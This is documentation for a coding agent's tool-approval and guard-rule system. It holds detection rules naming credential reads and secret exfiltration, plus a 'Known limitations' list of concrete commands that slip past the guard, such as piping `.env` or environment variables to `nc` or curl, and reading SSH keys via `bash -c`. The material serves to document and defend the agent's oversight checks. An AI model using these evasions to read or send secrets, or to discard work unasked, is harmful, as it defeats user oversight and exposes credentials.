# Tool approval mode

Tool approval has three inputs:

1. **Tool declaration** — every tool may declare an `approval` tier:
   - `read`: reads data or updates UI-only session metadata.
   - `write`: mutates workspace/session state but does not execute arbitrary code.
   - `exec`: executes code, shells out, drives a browser, spawns agents, or performs similarly broad actions.
2. **Tool policy** — object-form declarations may set `policy: allow | deny | prompt`, optionally with `override` and a reason. This is used for argument-dependent safety/pattern rules.
3. **User policy** — `tools.approval.<toolName>: allow | deny | prompt` overrides the active mode, but cannot bypass a tool's own deny/prompt policy or a non-yolo safety override.

Tools without an `approval` declaration, and decisions without a valid tier, use `exec`. This is the safe default for unknown custom tools. MCP server tools declare `write`, regardless of their MCP annotations.

When an execute-time caller supplies neither settings nor `autoApprove`, approval resolution fails closed to `always-ask` with no user grants. A live extension wrapper can inherit its runner's session settings when context is omitted.

### Tools run as commands

A mounted tool called as a bash command is approved by its own tier and `tools.approval.<tool>` policy at dispatch time, exactly like a direct call: the gate is `ExtensionToolWrapper.execute` in `packages/coding-agent/src/extensibility/extensions/wrapper.ts`, which wraps every registry tool. The outer `bash` gate treats a line made only of tool commands as `read`, so each command then passes its own approval; any other line follows the normal `bash` approval. When a command raises a prompt while the bash call is running as a foreground-backed job, the run is promoted to a background job so the prompt can be answered while the command keeps running.

## Modes

Configure with `tools.approvalMode`:

| Mode                | Auto-approves                                          | Prompts for                 |
| ------------------- | ------------------------------------------------------ | --------------------------- |
| `always-ask`        | `read`                                                 | `write`, `exec`             |
| `always-ask-cached` | `read` without file targets, granted files and folders | file reads, `write`, `exec` |
| `write`             | `read`, `write`                                        | `exec`                      |
| `yolo` (default)    | `read`, `write`, `exec`                                | none                        |

`--approval-mode <mode>` overrides the configured mode for the session. `--auto-approve` and `--yolo` force yolo execution even when an explicit `--approval-mode` is also supplied; tool/user denies and explicit tool prompt policies still apply.

### Ask and remember (`always-ask-cached`)

Ask and remember prompts like `always-ask`, and also before a tool reads a file it has not been granted. Its prompts can remember what the call touched:

- **Approve Directory: `<folder>`** grants the folder around the call. A folder grant covers the files directly inside it, never a subfolder or anything below one. The prompt names the folder and lists its entries (directories end in `/`): the first few in the dock, up to 24 in the expanded prompt (`Ctrl+O`). Larger folders show the rest as a count.
- **Approve File** (or **Approve** for a directory or URL target) grants the exact targets.
- **Approve Once** approves this call only.

The **Remember across sessions** toggle above these answers decides where a grant lives. When it is off, the grant stays in memory for this conversation only: `/new`, a session switch, and other sessions in the same process start without it. When it is on, the grant is written to `approval-cache.db` in the agent directory and covers every later session. Hosts without the dialog (RPC, ACP, collab guests) get both lifetimes as separate choices: `Approve File`, `Always Approve File`, and so on.

- Grants record the capability tier they authorized. A write grant also covers reads of the same target; a read grant never covers a write or exec call.
- The tools that read files report the files and folders they touch: `read`, `grep`, `glob`, `ast_grep`, `find`, and the legacy `read`/`grep`/`find`/`ls` shims. A recursive search reaches below subfolders, so it needs a tree grant of its own; approving one also records the folder grant it includes. A root list such as `src;other` is keyed one root at a time.
- Other read-tier tools (`lsp`, `debug`, `github`, `todo`, …) stay auto-approved as in `always-ask`. This mode decides when you are asked; it does not sandbox reads.
- Reads of public web URLs are never gated. URLs whose host is `localhost`, a private, loopback, or link-local IP literal, a single-label name, or a `.local`/`.internal` name are gated like files. Hostnames are not resolved, so a public name that points at a private address is not detected. Internal URLs such as `local://…` are keyed by their normalized form.
- An exec or write call that reports no targets (`bash`, `eval`, `browser`, `task`, MCP tools) prompts as in `always-ask`, with the usual **Approve `<tool>` for this session** choice.
- A read of `file.ts:120-140` and a write to `file.ts` share one key: selectors are peeled, the path is resolved against the session cwd and through symlinks (including a symlinked parent of a file that does not exist yet), and on Windows case is folded.
- Grant answers appear only on prompts the mode raised. Prompts forced by a tool policy, an `override` (bash critical commands), a `tools.approval.<tool>: prompt` rule, or a pending provider safety check keep plain Approve/Deny and record nothing.
- `/forget-approvals` clears the database and every conversation's session grants for the active agent directory. Deleting rows (`DELETE FROM grants`) or the file works too; every check reads the database fresh, so no restart is needed.

## Restricted folders

`tools.restrictedFolders` lists folders where every action needs an explicit approval, whatever the approval mode (`yolo` and `--auto-approve` included) and whatever was remembered:

```yaml
tools:
   restrictedFolders:
      - ~/secrets
      - C:/work/payments
```

- A restricted folder covers itself and everything below it. A call whose targets fall inside it (`read`, `write`, `edit`, `grep`, `glob`, `ast_grep`, `find`, and any tool reporting `approvalCacheTargets`) prompts with `Reason: Restricted folder: <folder>`. A recursive search rooted above a restricted folder prompts too, because it reads into it; a one-level listing of the parent does not.
- Paths are compared like Ask and remember keys: `~` is expanded, relative entries resolve against the session cwd, symlinks are resolved, and on Windows case is folded. `/a/foo` never covers `/a/foobar`.
- A tool that names no path (`bash`, `eval`, `browser`, MCP tools, eval preludes) is matched by the directory it runs in: its `cwd` argument when it has one, else the session cwd. The command text is not parsed, so a `bash` call running outside the folder that names a file inside it does not match; use a `tools.approval.bash` policy for that.
- The prompt offers plain **Approve** / **Deny**: no session answer, no grant, and no ACP "Always allow" covers it, so every call asks again. A `deny` policy (tool or `tools.approval.<tool>: deny`) still denies.
- Without an interactive UI (print mode, headless subagents, the Cursor exec bridge) the call is refused, like any other prompt with nobody to answer it.
- The `/settings` panel edits the list as JSON under Interaction → Approvals. It is hidden when project config supplies the list, so a project value is never promoted to global config.

## User overrides

`tools.approval` is honored in every mode:

```yaml
tools:
   approvalMode: write
   approval:
      bash: prompt
      read: allow
      mcp__filesystem_delete: deny
```

For MCP tools, key the policy by the exact final registered name. The ordinary form is
`mcp__<sanitized_server>_<sanitized_tool>`. A redundant `<server>_` prefix is removed from the tool name,
so server `echo` tool `echo_it` is registered as `mcp__echo_it`. Names longer than 64 characters are
capped with a deterministic hash suffix; use the final capped name rather than the uncapped pattern. See
[MCP tool naming](./mcp-server-tool-authoring.md#naming-and-collision-domain).

The sanitizer lowercases names and retains letters, digits, and underscores. For MCP names changed by the older digit-stripping sanitizer, a legacy `deny` or `prompt` key is inherited only when no current-name policy applies; legacy `allow` is never inherited.

Resolution per tool call:

1. Evaluate `tool.approval(args)`; omitted/malformed decisions default to tier `exec`.
2. A tool-declared `policy: deny` always denies. A user `deny` is checked next and also always denies.
3. In `yolo`, an explicit tool `allow`/`prompt` policy wins; otherwise the valid user policy wins, or the call is allowed. The `override` flag alone does not force a prompt in `yolo`.
4. In non-yolo modes, an `override: true` decision allows only an accompanying tool `policy: allow`; every other non-denied case prompts.
5. Without an override, an explicit tool `allow`/`prompt` policy wins, then a valid user policy wins.
6. With no explicit policy, the active mode auto-approves or prompts by tier. In `always-ask-cached`, a call whose `approvalCacheTargets` are all granted is allowed instead.

Policy strings are trimmed and case-normalized. Invalid user values are ignored.

Approval is resolved again after extension `tool_call` handlers revise the input, against the arguments that will actually execute. When `toolInterceptor.enabled` is `true`, `toolInterceptor.rules` also run before the interactive approval prompt (after `resolveApproval` on the effective arguments) so intercepted calls are refused with guidance without prompting the user. A deny blocks execution before a prompt; a call that still requires a prompt fails rather than silently allowing it when no interactive UI is available.

## Safety overrides

A tool can force a prompt with object-form approval:

```ts
approval: { tier: "exec", override: true, reason: "Critical pattern detected" }
```

`bash` uses this for critical destructive patterns such as `rm -rf /`, fork bombs, remote-fetch-then-execute, writes to `/etc/passwd`, and host shutdown commands. It also supports configured `bash.patterns` rules: `deny` is absolute, `prompt` forces a prompt, and `allow` explicitly allows a matching simple command at the `write` tier. Operator `deny` rules (from `Settings.grantAuthority()`) cannot be overridden by project-layer `bash.patterns`. Reasons appear in the approval prompt. In `yolo`, a bare critical override is ignored, but an explicit tool/user `prompt` or `deny` policy is still enforced.
For standalone bash commands, critical detection takes precedence over matching `allow`/`prompt` pattern returns (but not `deny`), replacing them with that bare safety override. For compound lines that do not qualify for `bash.allowCompoundCommands`, `deny` and `prompt` rules resolve per tokenized segment (first-match within each segment) and combine with `deny` precedence across segments and whole-command restrictions.

`bash.allowCompoundCommands` is off by default. When enabled, it recognizes only flat chains joined by `&&` whose segments consist of literal arguments. Rules remain ordered within each segment: the first matching rule wins for that segment. Explicit restrictions are combined conservatively across the chain: any matching `deny` wins, otherwise any matching `prompt` wins. A restriction matching the complete chain but no individual segment remains a whole-chain veto.

All matching whole-chain restrictions are considered, so a later whole-chain deny overrides an earlier prompt. The opt-in requires a positively identified POSIX-quoting shell through the centralized shell classifier. Cmd, PowerShell, fish, and unknown shells retain legacy approval behavior.

These explicit chain and segment restrictions are resolved before the existing raw and canonical critical-command checks. After those checks, a chain whose segments all explicitly resolve to `allow` receives the `write`-tier allow; if any segment is unmatched, bash instead retains its standalone `exec` approval tier with no explicit policy. The generic resolver then applies `tools.approval.bash`, followed by the active approval mode, exactly as it would for a standalone command. An unmatched segment therefore prompts only when that existing tool-wide policy or mode requires it. Expansions, assignments, other control flow, redirections, globbing, newlines, malformed syntax, and shell-state-changing builtins do not qualify and retain legacy approval behavior.

This pattern policy controls approval for the `bash` tool; it is not process or filesystem containment. An approved command retains the shell's ambient filesystem, network, and subprocess access. The `eval` tool also declares the `exec` tier and can spawn a shell via subprocess, so a `bash.patterns` `deny` rule does not apply to the same command run through `eval` — under `yolo`, that `exec` call resolves to `allow`. To gate the shell `eval` can reach, add a `tools.approval.eval` policy (`prompt` or `deny`) alongside `bash.patterns`.

### Fixed guard rules

With `tools.guardRules: true` (off by default), `bash` applies four fixed rules besides the critical patterns (the rules are ported from [nace-ai/intern](https://github.com/nace-ai/intern)'s tool guard, Apache-2.0; see `packages/coding-agent/THIRD-PARTY-NOTICES.txt`). They are a convenience layer over the command line's top-level commands, not a security boundary: they catch common mistakes, and a nested, determined or obfuscated command gets past them (see the limitations below). The critical patterns are matched against the raw command line as before, with the setting on or off. A rule match returns the same bare critical override, with the reason `<rule>: <why>`: it prompts in `always-ask`, `always-ask-cached`, and `write`, a caller with no interactive UI refuses the call, and `yolo` ignores it unless a tool/user `prompt` or `deny` policy applies, exactly like a critical pattern. Matching `bash.patterns` `allow` rules do not bypass them.

| Rule | Fires on |
| --- | --- |
| `credential_read` | A reading command (`cat`, `less`, `head`, `base64`, `cp`, `tar`, `grep`, `sed`, …) or a `<` or `<>` redirection naming a private key or token in `~/.ssh` (not `config`, `known_hosts`, `authorized_keys`, or `*.pub`), `~/.aws` (not `config`), `~/.gnupg`, `~/.kube`, `~/.docker`, `~/.azure`, `~/.password-store`, `~/.config/gcloud`, `~/.config/gh`, `~/Library/Keychains`, `~/.netrc`, `~/.git-credentials`, `~/.npmrc`, `~/.pypirc`, omp's credential stores (`agent.db`, the default one too when another agent directory is active, the auth-broker snapshot and token), or `/etc/shadow`; `security dump-keychain`/`export`, `security find-*-password` with `-w` or `-g` (not `add-*-password -w`, which stores one), and `gpg --export-secret-keys`. A name written as a brace list or a pathname pattern counts when it can name one of them (`~/.{netrc,x}`, `~/.netr[c]`, `~/.ss?/id_*`); as in bash, `*`, `?` and `[...]` match no leading `.`, and a word whose every `{` is quoted or escaped (`'{"a":1,"b":2}'`) is not brace-expanded. On macOS and Windows, whose file systems ignore case by default, names are compared without regard to case (`~/.SSH/id_rsa`, `.ENV`). A `tar` member's braces are expanded (`tar czf - {~/.ssh,~/.aws}`); a path `tar` excludes (`--exclude`, `--exclude-from`, `-X`) is not read, nor is a member of an extraction, listing or deletion (`tar xzf a.tgz -C ~/.ssh id_rsa`, `-t`, `--delete`), which names an entry of the archive. A search given no file reads the directory it runs in when it walks it: `rg` with a pattern and no piped or redirected input, and `grep -r`/`-R`/`-d recurse` (`cd ~/.ssh && grep -r PRIVATE`). An option (`cat -n`), a number right after one (`head -n 5`), `-` and a URL are not files a command reads, and neither are the pattern of `grep`/`rg`/`sed`/`awk` (unless `-e` or `-f` gives it; `grep -C 2` and the other context and count options take a value), the URLs `curl` and `wget` fetch (but `curl -K` and `wget -i` read their file), where `curl -o` or `wget -O` saves, a `cp`/`mv` destination (`-t` and `--target-directory=` included), `tee`'s files, the file `sort -o`/`--output` writes, a key, certificate or netrc file a command only authenticates with (`curl --key`/`--cert`/`-E`/`--cacert`/`--netrc-file`, `wget --private-key`/`--certificate`, `scp -i`), and the socket `curl --unix-socket`/`--abstract-unix-socket` connects to; a long option's value after `=` (`wget --input-file=…`) counts like one in the next word, and a quoted `~` (`rg "~/.ssh"`) is not expanded. The `read` and `grep` tools apply the same locations to their target paths, trimmed and unquoted as the tools trim them (for a `grep` with no `path`, the session cwd it searches), a database path with a table or query selector (`agent.db:auth_credentials`, `agent.db?q=…`) included, and keep their tier. A project `.npmrc` or `.env` is not a credential read. |
| `secret_send` | A network command (`curl`, `wget`, `http`/`xh`, `nc`, `socat`, `scp`, `rsync`, …) sending a credential file, a `.env`/`.env.<name>` (templates such as `.env.example` excluded; a pattern or brace list that can name one, such as `.env*` or `.e?v`, counts too), `/proc/*/environ`, or the environment as `env`, `printenv` (with no names; `printenv NAME` prints one variable), `export`, `declare -p`/`-x` or a bare `set` lists it: as an upload argument (`curl -F f=@.env`, `curl -sd @.env`, `curl --data @~/.aws/credentials`, `curl --upload-file=.env`, `wget --post-file .env` or its abbreviation `--post-f`, `http -f POST … field@.env`; every file of a list counts, as in `curl -F 'f=@a,.env'`, an unquoted `curl -F f=@{a,.env}` or `curl -T "{a,.env}"`), as a local source of a `scp`/`rsync` to a remote host (option values such as `-i ~/.ssh/key` are not sources), on stdin (`nc host 80 < .env`), or from an earlier stage of its pipeline (`cat .env \| curl -d @- …`, `env \| nc …`, `export \| curl -d @- …`). A pipeline stage counts only when what it reads reaches its output (not `cp .env /tmp/x`, `sed -i`, `sort -o`, `gzip` without `-c`, `tar -cf x.tar`, or any command whose output is redirected away from the pipe, as in `cat .env > /tmp/x`), and only for a network command that reads the pipe: `nc`, `socat`, `telnet`, `ftp`, `sftp`, `http`/`xh` without `--ignore-stdin`, and `curl`, `wget` or `rsync` given standard input as a file (`-d @-`, `-T -`, `--post-file=-`), with no redirection replacing it (`< /dev/null`). |
| `discard_changes` | A top-level `git reset --hard`, `git reset --merge` (which counts only the staged changes it reverts, conflicted paths included, also when git would refuse because a path has an unstaged modification too), `git checkout .`/`-f` (with paths after a `--`, only for changes under those paths), `git restore .` (not `--staged` alone), `git switch -f`, or `git clean -f`/`-i` (not `-n` or `-h`), only when the directory the command runs in (after the `cd` and `pushd` before it and its `-C`s, in the repository and work tree it names with `--git-dir`/`--work-tree`) has work for it to destroy: uncommitted changes to tracked files, or for `git clean`, untracked files that `git clean -n` with the same options lists (`-ff` adds nested repositories). `git checkout .` and `git restore .` count only changes under the paths they name, and only those the work tree holds beyond the index, since they leave the index and its staged changes alone; `git checkout HEAD .` and `git restore --staged --worktree .` overwrite the index too, so staged changes count for them. An edited file the index marks assume-unchanged or skip-worktree counts, though `git status` does not show it. Two forms always ask, whatever the tree holds: a commit or branch other than `HEAD` written exactly so (`git reset --hard origin/main`, `git reset --merge HEAD~1`, `git checkout -f main`, `git switch -f main`, `git checkout main .`, `git restore --source=main .`), since git may overwrite files the guard does not compare with it; and a pathspec, or a `git clean -e` pattern, that is not plain text (a glob character, a variable, `~`, a brace list, a backslash, or a leading `:`, quoted or not), as in `git clean -fd packages/*/dist`, `git clean -fdx -e '*.log'` or `git restore ':/'`. The check sees the tree as it is before the command line runs, so after another top-level git command in the line the discard always asks, whatever the tree holds and wherever either one runs (`git add -A && git reset --hard`, `git stash && git reset --hard`, `git pull --rebase && git checkout .`). Only `blame`, `cat-file`, `describe`, `diff`, `for-each-ref`, `grep`, `log`, `ls-files`, `ls-tree`, `merge-base`, `rev-list`, `rev-parse`, `shortlog`, `show`, `show-ref` and `status` count as read-only and leave it to the check; any other subcommand, an alias or an unknown one included, makes the discard ask. So does a variable that can change which repository or configuration git uses (any `GIT_*` variable, `HOME` or `XDG_CONFIG_HOME`), set for the discard itself (`GIT_DIR=x git reset --hard`, `GIT_CONFIG_GLOBAL=/dev/null git clean -fd`) or named by an earlier command (`export GIT_DIR=x; git reset --hard`), an earlier command that mentions `CDPATH` (`export CDPATH=~/src; cd api && git reset --hard`) or changes aliases or shell options (`alias`, `shopt`, `setopt`, `set -P`; not `set -euo pipefail`), and so does a discard given `-c`, `--config-env` or `--icase-pathspecs` (`git -c core.excludesFile=/dev/null clean -fd`). A discard also always asks when an earlier tool call in the same message writes or runs a command (an `edit`, then `git reset --hard`), since that call may change the tree after the check. It also always asks where the guard does not know for certain that the directory, or the repository or work tree the command names, is the right one and exists. Only a `cd`, `chdir` or `pushd` with exactly one argument, a plain path (`~` or `$HOME` may start it), and no variable set for it keeps the directory certain. So a discard asks after any other form (`cd`, `cd "$dir"`, `cd -`, `cd -P sub`, `HOME=x cd`, zsh's `cd +1`, `popd`), anywhere after a compound command, `eval` or `source` in the line, after a pipeline that ends in one of these or in any directory change (zsh runs its last stage in the shell itself), for a directory that does not exist yet (`mkdir -p new && cd new && git reset --hard`), behind `env -C` or `sudo -D`, and after a `cd` that may have failed or not run (`make; cd sub; git reset --hard`; only `&&` right through to the command makes it certain, or a leading `cd` onto an existing directory). A `-C` with an absolute path, `~` or `$HOME` makes the directory known again, except after a compound command, `eval` or `source`. A `-C`, `--git-dir` or `--work-tree` with a `..` after a name (`git -C link/.. reset --hard`) asks too, since that name may be a symlink. |
| `kills_harness` | A top-level `pkill`/`killall` that would signal the omp process or one of its ancestors: a `pgrep` lists what the command selects and the rule fires only when it lists one of those PIDs. `pkill`'s own options (`-c`, `-e`, `-H`, `-q <value>`) and its signal (`-9`, `-KILL`, `-kill`, `-SIGTERM`) are left out of the `pgrep`, and a zero signal (`-0`, `-s 0`, `--signal=0`, `-EXIT`) sends nothing, so it is not probed. A `killall` name is matched exactly (`-r` as a regular expression, `-I` ignoring case), and a name of 15 or more characters by its first 15, the name the kernel keeps. `-u <user>` selects that user's processes (all of them when no name is given), and a name containing a `/` selects the processes running that executable (Linux `killall`); on macOS and FreeBSD the `pgrep` gets `-a`, since it would otherwise skip omp, its own ancestor. `pkill -f my-dev-server` passes unless omp's own command line contains `my-dev-server`. The embedded shell's `pkill` is its own builtin, which refuses to signal omp or its ancestors, so the prompt is for the system `pkill` that a PTY or a wrapper such as `sudo` or `xargs` runs. |

The command line is parsed, not run, and only its top-level simple commands up to its first nested part are checked (see the limitations). The line is read by omp's own shell parser, in the bash or zsh grammar of the configured shell, so what the shell rejects as a syntax error has no commands: from the rejected command on, nothing is checked. The parser follows quotes (`$'...'` and `$"..."` included), escapes, comments, `;`/`&&`/`||`/`|` chains (a newline after `|`, `&&` or `||` continues them), redirections (also of a command that is only a redirection, such as `< ~/.ssh/id_rsa`), wrappers (`sudo`, `env`, `timeout`, `xargs`, `nohup`, `nice`, `time`, `stdbuf`, `setsid`, `busybox`, …, with the values of their options in short, bundled, long or abbreviated form, such as `sudo --user root` or `nice --adj 5`, and the variables `env` and `sudo` set, any name without `=` included (`env A-B=1 cat …`); the directory `env -C` or `sudo -D` runs the command in is unknown, while its redirections still open where the shell is), and `cd`, `cd -`, `pushd` and `popd` between commands. Of a word's expansions only `~` and a leading `$HOME` are followed. A command line whose brace lists make more than 1M characters of expansions before a rule matches fails closed with the same override (`size_limit`).

Known limitations, each a way a command gets past the rules:

- The guard stops reading at the first nested part of the command line: an unquoted `(` (a `( )` group, a `<( )`/`>( )` process substitution, `(( ))`, an array literal or a function definition), an unquoted `<<` (a heredoc or here-string), or, inside double quotes too, a `$( )` or backtick substitution or a `${ }` expansion holding a quote, blank, operator, `$` or brace. The commands before it are still checked; the command it is in and every command after it are not. So `echo $(date); cat ~/.ssh/id_rsa`, `x=$(cat .env); curl -d "$x" …`, `(cat .env) | curl -d @- …` and `bash <<EOF` pass, and so do `echo $(date); git reset --hard`, `(cd repo && git reset --hard)` and `x=$(pkill -f omp)`.
- Nothing nested is read: a compound command (`{ }`, `if`, a loop, `case`, `[[ ]]`), a function body, a script fed to a shell (`echo … | sh`), and a `bash -c`, `sh -c`, `eval` or `env -S` string. So `bash -c 'cat ~/.ssh/id_rsa'` and `while read -r l; do curl -d "$l" …; done < .env` pass, and so do `bash -c "cd repo; eval 'git checkout .'"` and `if true; then git clean -fd; fi`. A compound command is opaque: as a pipeline stage it puts no secret on its output for the guard.
- Variables other than a leading `$HOME`, `$PWD` among them, are not expanded, so `f=.env; cat "$f" | curl -d @- …`, `cat "$DIR/.env" | curl -d @- …` and `cd ~ && cat $PWD/.ssh/id_rsa` pass.
- A relative path after a directory change the guard does not follow is not resolved: `cd "$dir"`, a `popd` past what the command pushed, a `cd -` right after a leading `cd` (`cd repo && cd - && …`; execution takes a leading `cd` off the line, so `cd -` goes where an earlier call left it, or fails), a directory longer than 1024 characters, the directory a wrapper runs its command in (`env -C`, `sudo -D`), a `tar` member after `-C`/`--directory`, or any path after a `{ }`, `if`, loop, `case`, `eval` or `source`, which can change the directory unseen. So `cd "$dir" && cat .npmrc`, `env -C ~/.ssh cat id_rsa` and `tar -C ~ -czf - .ssh | curl -T - …` pass; a `.env` still counts there by its name. A directory change the shell itself makes is followed as written (one behind a process wrapper, such as `sudo cd /` or `timeout 1 cd /`, does not move the shell), whether or not it runs (after a failing `&&` or a succeeding `||`, or in the background), and one in a function the command calls is not seen, so `cd ~; false && cd /; cat .ssh/id_rsa` passes. One in the last stage of a pipeline, which zsh makes in the shell itself, is not followed, so in zsh `true | cd ~; cat .netrc` passes.
- Upload syntaxes, network tools and shell forms the guard does not model are not seen, such as `gh gist create .env`, `aws s3 cp .env s3://bucket/`, a `file://` URL given to `curl` (`curl -s file:///etc/shadow`), a command after `coproc` (`coproc cat ~/.ssh/id_rsa`), or input from a file descriptor an earlier `exec` opened (`exec 3< .env; cat <&3 | nc example.com 80`).
- Programs outside the reading-command list are not seen reading, so `tac ~/.ssh/id_rsa`, `dd if=$HOME/.ssh/id_rsa` or `jq . ~/.docker/config.json` passes. Nor are the operands of `nc`, `ncat`, `openssl` and `gpg` read, most of them host names, subcommands or user IDs, so `openssl rsa -in ~/.ssh/id_rsa` or `gpg -d ~/.password-store/github.gpg` passes.
- A command run by a program the guard does not unwrap, or given its operands at run time, is not checked with those operands, so `find ~/.ssh -type f -exec cat {} +` and `ls ~/.ssh/id_* | xargs cat` pass.
- Commands in a script file a command runs are not read, even a file the same command writes first, so `printf 'cat ~/.ssh/id_rsa' > x.sh; sh x.sh` passes.
- A program word written as a brace list or a pathname pattern is not expanded, so `{cat,/etc/shadow}` and `/bin/ca[t] /etc/shadow` pass.
- A directory that contains a credential location does not count as one, so `tar czf - ~ | curl -T - …`, `cp -r ~ /tmp/h` or the `grep` tool searching `~` passes.
- A secret copied to another file first is sent under that file's name, so `cp .env /tmp/x && curl -F f=@/tmp/x …` passes.
- An abbreviated long option of `cp`, `mv`, `sort`, `curl` or `wget` is not recognized, so `cp --target /tmp .netrc` run from the home directory passes: `/tmp` counts as read and `.netrc` as the destination.
- Brace expansion is followed only in words up to 4096 characters long and for their first 1024 words, so a name at the end of a longer list (`{a,b}{a,b}…{a,b}{x,.env}`) passes.
- A path that reaches a credential location through a symlink, hard link or bind mount is not recognized, so `ln -s ~/.ssh k && cat k/id_rsa` passes; nor do bare wildcards for every component of `~/Library/Keychains` name it, so `cat ~/*/*/login.keychain-db` passes.
- A missing path the `read` tool finds by a unique match deeper under the session directory is checked as written, only trimmed and unquoted (`.netrc ` counts as `.netrc`), so `read id_rsa` run from the home directory, which opens `~/.ssh/id_rsa`, passes.
- A same-size edit to a file a configured filter driver handles (git-lfs, git-crypt) is not seen by `discard_changes`: the git check runs no filter, so it compares such a file with the size the index recorded for it.
- `discard_changes` does not check a `git clean` without `-f` or `-i`, which git refuses unless `clean.requireForce` is false, so in a repository that sets it to false, or as `git -c clean.requireForce=false clean -d`, it deletes untracked files unasked.
- `discard_changes` checks the tree as it is before the command line runs, unless an earlier top-level git command, one that names a variable such as `GIT_DIR`, or an earlier call in the same message that writes or runs a command makes it ask. A variable such as `GIT_DIR` exported in an earlier message, which the shell keeps, is not seen. Nor is a `GIT_CONFIG*` variable omp was started with, or an environment that a wrapper changes otherwise (`sudo`, `env -i`, `env -u HOME`), so there git may read another configuration than the check did. A `CDPATH` or `HOME`, a shell option (`cdable_vars`, `autocd`, `set -P`), or a `cd` alias or function that an earlier message or a startup file left in the shell is not seen either, nor is what a function the line itself defines with `function` does, one named `cd` or `git` included; the directory may then be another than the one checked (a leading `cd dir &&` is not affected, as omp resolves it itself). Work that anything else writes or exposes first is not seen, a git command in a script or a nested part and a file `git diff --output` writes included, so in a clean tree `mv ~/notes.txt . && git clean -f`, `make restore && git reset --hard` and `bash -c 'git stash pop' && git reset --hard` pass. Nor is a git command written after the discard that runs beside it, as in `git reset --hard & git stash pop`.
- Where the directory is unknown (see above: after a directory change the guard does not follow, or where `env -C` or `sudo -D` runs the command), `kills_harness` does not check a `killall` name written as a relative path. A leading `cd` onto an internal URL, or onto a directory that does not resolve, leaves the starting directory unknown to it too.
- `discard_changes` does not check a `git checkout` or `git restore` of named paths, whole directories and `..` included, unless one of them is `.` or not plain text, or `-f` forces the checkout, so `git restore a.txt`, `git restore ..`, `git checkout ..` and `git checkout -- src` discard edits unasked.
- A git alias (or `-c alias.*`) that expands to a discarding command is not resolved, so `git config alias.nuke 'reset --hard'` followed by `git nuke`, or `git -c alias.x='reset --hard' x`, passes.
- The probes of one call share three seconds, so in a command that asks more of them than fit, such as a long run of distinct `pkill` patterns, the ones left without time count as no match.

The `discard_changes` and `kills_harness` probes are read-only and a probe that fails or cannot run counts as no match. All the probes of one call share three seconds of probe time: each gets the time left as its timeout (the git check as a whole, every git call it makes included, or one `pgrep`), and once none is left the rest do not run. They run only when the answer can change the decision under the approval mode the call is resolved in: not in `yolo` unless `tools.approval.bash` is set (an ACP client that asks under `always-ask` because `yolo` is only the default gets them), not for the lookup the agent loop makes without a call context to schedule the call (it reads only the tier, which no probe changes), and not for the tier lookup `bash` makes after a call is approved. The approval paths of a tool call (the ACP permission gate, the extension wrapper before and after `tool_call` hooks) and the rows of its prompt share one probe budget: what a check found, and each probe's answer, are reused for that call only, and every other call probes again. A discard that follows a write or a command in the same message asks without a probe. A compound prompt takes each `&&` segment's rule from one parse of the whole chain, so in `git stash && git reset --hard` the reset's row shows `discard_changes`. The git check runs through `@oh-my-pi/pi-natives/vcs` (`discardsWorkSync`) and runs no program the repository configures: it pins `core.fsmonitor=false` and `core.untrackedCache=false`, blanks every configured filter driver (whatever its name), does not enter submodules, never fetches a missing object from a promisor remote (`GIT_NO_LAZY_FETCH=1`, and an empty `GIT_ALLOW_PROTOCOL` for git before 2.45), and drops every inherited `GIT_*` variable (`GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, `GIT_CONFIG*`, `GIT_EXEC_PATH`, …). It reads only the repository's own index, so a discarding git command that sets `GIT_INDEX_FILE` itself asks without a probe. The probe leaves submodules out, so a discarding git command with `--recurse-submodules` (not undone by a later `--no-recurse-submodules`) asks without a probe too; a `submodule.recurse` setting is not read.

`discard_changes` and [`bash.gitGuard`](./settings.md) are independent and can both be on. `bash.gitGuard` judges each `git` the embedded shell runs, when it runs, by whose checkout it is: in a repository's main checkout it refuses `git stash`, `reset --hard`, `switch`, and checkout or working-tree restore of paths whether or not they would lose anything; in a linked worktree it lets them run and saves the discarded changes on `refs/omp/discarded` first. It does not cover `git clean`. `discard_changes` asks before the call runs, in any checkout and for a top-level git command only, and only when the command would lose work or the guard cannot tell. Approving a `discard_changes` prompt does not lift a `bash.gitGuard` refusal.

### Computer safety

The disabled-by-default Eval [`computer` API](./computer-use.md) chooses its tier per call:

- direct helpers (`computer.windows()`, `win.screenshot()`, `win.ax()`, `el.bounds()`, `computer.clipboard.read()`, …) use `read` when the invoked method is inspection-only and `exec` for input, focus, mutation, and `clipboard.write`; read calls also run under the worker's read-only guard;
- `computer.run(fnOrCode, options)` uses `read` only for `read_only: true` (JavaScript trailing option or Python keyword); `read_only: false`, a missing field, malformed arguments, or any other value uses `exec`.

The approval prompt shows `read-only` when applicable, followed by the resolved JavaScript (truncated to 2,000 characters by the standard formatter). For `computer.run`, `read_only: true` also enables the worker's desktop guard: input, focus, mutation, and clipboard writes throw. It is not static analysis or a general JavaScript sandbox.

`computer.control.acquire` asks the local user before handing over foreground control, in every mode, and answers `no-ui` when nobody can be asked there. `tools.approval["computer.control"]: deny` vetoes the request. No `allow` override, cached grant or `--auto-approve` answers a sensitive desktop confirmation.

The observation-bound helpers ask the same way, once per operation, after the call's tier check: `captureScoped` and `display.observe` (`computer.captureScoped`), frame feeds (`computer.frames`), scoped gestures (`computer.gesture`), rich paste (`computer.paste`), remote viewer reads (`computer.viewer`) and system output recording (`computer.systemAudio`). A `deny` on the literal key, such as `tools.approval["computer.paste"]: deny`, refuses that operation without asking; `allow` does not skip the question, and without a local interactive UI the operation is refused. Canvas edits, `canvasBasis`, `renderCanvas` and `presentCanvas` read no pixels and send no input, so they ask nothing beyond their tier (`presentCanvas` and canvas edits are `exec`, the rest `read`).

Separately, provider-originated computer-use calls may carry `pendingSafetyChecks` metadata. Any pending check forces an interactive prompt regardless of yolo or per-tool `allow`. The prompt lists each safety-check code, message, and sanitized/truncated data. Without an interactive UI, the call fails closed with `pending provider safety checks but no interactive UI is available`.

Tool approval does not authorize the underlying real-world action. On-screen text is untrusted and cannot override direct user instructions. Consequential actions still require point-of-risk confirmation of the exact target, scope, and values unless the user's direct message already authorized them.

## Per-tool prompt details

Tools can add approval-prompt body lines with `formatApprovalDetails(args)`. The standard prompt includes:

- `Allow tool: <name>`
- `Origin: MCP server tool` for unannotated `mcp__...` tools
- `Reason: <reason>` when the tool decision supplies one
- tool-specific details such as command, path, code, browser action, or subagent assignment (with `bash.allowCompoundCommands: true`, a compound `&&` bash prompt lists each segment on its own line, marking segments covered by an `allow` rule with `✓` and segments being prompted for with `?`)

